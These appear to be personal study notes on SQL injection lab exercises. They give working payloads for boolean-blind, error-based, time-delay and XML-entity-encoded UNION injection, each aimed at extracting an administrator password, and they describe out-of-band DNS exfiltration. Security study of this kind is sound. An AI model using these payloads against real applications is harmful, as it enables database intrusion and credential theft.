## Lab 10: Blind SQL injection with conditional responses
Response from application inclues `Welcome back` if query returns any rows using `TrackingId=xyz' AND '1'='1`
![alt text](image.png)

### Steps:
1. Find table `users` by running: `TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a`
2. Find user name `administrator` exists: `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a`
3. Find `password` length:  `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator'AND LENGTH(password)>1)='a`. Repeat until password length is found. 
4. Length is `20`
5. Find the first letter of the password: `TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a`

### **Burp Intruder** steps:
1: ![alt text](image-1.png)
2: ![alt text](image-2.png)
3: ![alt text](image-3.png)
4: Repeat 20 times
# Injecting SQL in Strings
Successful Query attack:
```sql
TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--; Path=/; Secure; HttpOnly;
```
### Key points
- Identify progresively that query is successful
- Adapt to server/DB side constrains like query length

## Exploiting blind SQL injection by triggering time delays.
Example: 
```sql
'; IF (SELECT COUNT(Username) FROM Users WHERE Username = 'Administrator' AND SUBSTRING(Password, 1, 1) > 'm') = 1 WAITFOR DELAY '0:0:{delay}'--
```
### Key points
- Find the proper query syntax
- Use the specific `SQL` language to delay the response
- Success consists of triggering a correct query that delays the response. For this you need to time the call.
- Submit query to calculate first the lenght of the password

## SQL injection using out-of-band (OAST)
Exploiting blind `SQL` injection using out-of-band `OAST` techniques 
Consists of executing an `SQL` query that triggers a `DNS` lookup to an external controled `DNS` server the attacker is able to check.

Depending on `SQL` langauge `DB` server, syntax changes.
Out-of-band `OAST` techniques are a powerful way to detect and exploit blind `SQL` injection, due to the high chance of success and the ability to directly exfiltrate data within the out-of-band channel. For this reason, `OAST` techniques are often preferable even in situations where other techniques for blind exploitation do work.

### SQL injection in different contexts.
Some websites take input in `JSON` or `XML` format and use this to query the database.
Example:
```xml
<stockCheck>
    <productId>123</productId>
    <storeId>999 &#x53;ELECT * FROM information_schema.tables</storeId>
</stockCheck>
```
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>2</productId>
    <storeId>2 &#x53;ELECT password FROM users WHERE username='administrator'</storeId>
</stockCheck>
```
Example of successful attack:
```xml
<?xml version="1.0" encoding="UTF-8"?><stockCheck><productId>2</productId><storeId>2 &#x55;&#x4E;&#x49;&#x4F;&#x4E;&#x20;&#x53;&#x45;&#x4C;&#x45;&#x43;&#x54;&#x20;&#x70;&#x61;&#x73;&#x73;&#x77;&#x6F;&#x72;&#x64;&#x20;&#x46;&#x52;&#x4F;&#x4D;&#x20;&#x75;&#x73;&#x65;&#x72;&#x73;&#x20;&#x57;&#x48;&#x45;&#x52;&#x45;&#x20;&#x75;&#x73;&#x65;&#x72;&#x6E;&#x61;&#x6D;&#x65;&#x3D;&#x27;&#x61;&#x64;&#x6D;&#x69;&#x6E;&#x69;&#x73;&#x74;&#x72;&#x61;&#x74;&#x6F;&#x72;&#x27;
</storeId></stockCheck>
```
Where the following query is `XML` encoded:
```sql
UNION SELECT password FROM users WHERE username='administrator'
```